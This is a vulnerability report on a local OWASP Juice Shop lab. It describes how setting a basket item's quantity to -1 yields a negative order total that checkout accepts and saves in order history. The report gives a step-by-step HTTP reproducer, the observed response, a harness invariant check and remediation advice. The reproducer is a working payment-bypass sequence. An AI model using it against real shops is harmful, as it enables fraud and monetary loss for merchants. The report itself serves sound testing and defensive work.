# Negative order total accepted at checkout (payment bypass)

| | |
|---|---|
| **Target** | OWASP Juice Shop (local Docker lab, `http://127.0.0.1:3000`) |
| **Date** | 2026-12-12 |
| **Severity** | **CRITICAL** |
| **Class** | Business logic / improper input validation (negative quantity → negative order total) |
| **Status** | Confirmed end-to-end; persisted in order history |

## Summary

The basket-item API accepts a negative `quantity`. The negative value is
carried into the line total, the order total, and the persisted order record.
Checkout accepts the order. An attacker can therefore place an order with a
negative total, which is a payment bypass if the application credits the
balance (store credit, wallet, refund, or account balance).

The basket-only check is HIGH (`quantity: -1` accepted). The checkout and
order-history check raises this to CRITICAL because the negative total is
persisted as an order.

## Reproducer

```http
# 1. Authenticate as any user
POST /rest/user/login HTTP/1.1
Content-Type: application/json

{"email": "<user>", "password": "<password>"}

# 2. Create a delivery address
POST /api/Addresss HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"FullName":"Rt Test","MobileNum":"1234567890","ZipCode":"12345",
 "StreetAddress":"1 Test St","City":"Testville","State":"TS","Country":"US"}

# 3. Add an item to the basket
POST /api/BasketItems HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"BasketId": 6, "ProductId": 1, "quantity": 1}

# 4. Set the quantity negative
PUT /api/BasketItems/9 HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"quantity": -1}

# 5. Checkout
POST /rest/basket/6/checkout HTTP/1.1
Authorization: Bearer <token>
Content-Type: application/json

{"couponData": null,
 "orderDetails": {"paymentId": 1, "addressId": 7, "deliveryMethodId": 1}}

# 6. Verify the persisted order total
GET /rest/order-history HTTP/1.1
Authorization: Bearer <token>
```

## Observed response

`GET /rest/order-history` returned the order with a negative total:

```json
{
  "status": "success",
  "data": [
    {
      "orderId": "7690-80cfa30301f49257",
      "paymentId": 1,
      "addressId": 7,
      "delivered": false,
      "email": "<redacted>",
      "totalPrice": -1,
      "products": [
        {
          "quantity": -1,
          "id": 1,
          "name": "Apple Juice (1000ml)",
          "price": 1.99,
          "total": -1.99,
          "bonus": 0
        }
      ],
      "bonus": 0,
      "deliveryPrice": 0.99,
      "eta": "1"
    }
  ]
}
```

Checkout itself returned `200` with an `orderConfirmation` value.

## Invariant assertion

```json
{"op": "min", "path": "data.0.totalPrice", "value": 0, "severity": "CRITICAL"}
```

Harness result:

```text
[CRITICAL] Invariant violated: negative-quantity-checkout (baseline)
           data.0.totalPrice min 0; actual=-1 (expected >= 0)
```

The flow ran:

1. create address (`data.id`)
2. create basket item (`data.id`)
3. set quantity `-1`
4. checkout
5. read order history

## Impact

- A user can create an order whose total is negative.
- If the application credits the difference to store credit, wallet balance,
  or a refund, this converts directly to monetary loss.
- Even without a credit path, it bypasses the normal price invariant and can
  corrupt order, accounting, and fulfilment records.
- It is a business-logic flaw, not merely a missing validation message.

## Remediation

1. Enforce `quantity >= 1` server-side on basket-item create and update.
2. Reject `totalPrice < 0` at checkout.
3. Reject any line total `< 0`.
4. Recompute all totals server-side from product price and validated
   quantities; never trust client-supplied quantities or totals.
5. Add a regression test: negative/zero quantity cannot reach checkout.

## Evidence

- Flow config:
  `/tmp/opencode/labs/flow-neg-checkout.json` (local lab run; draft logic is
  in `docs/flow.md`)
- Harness output:
  `/tmp/opencode/labs/flow-neg-checkout.log`
- Invariant implementation: `invariant.py`, `modules/flow_engine.py`
- The lab is disposable; the two negative-total test orders remain in its
  database and are not customer data.

## Notes

- `quantity: 0` was also accepted by the API; the checkout proof uses `-1`.
- This finding is against an intentionally vulnerable local lab, not a bounty
  target. It is a regression/benchmark proof for the flow engine.
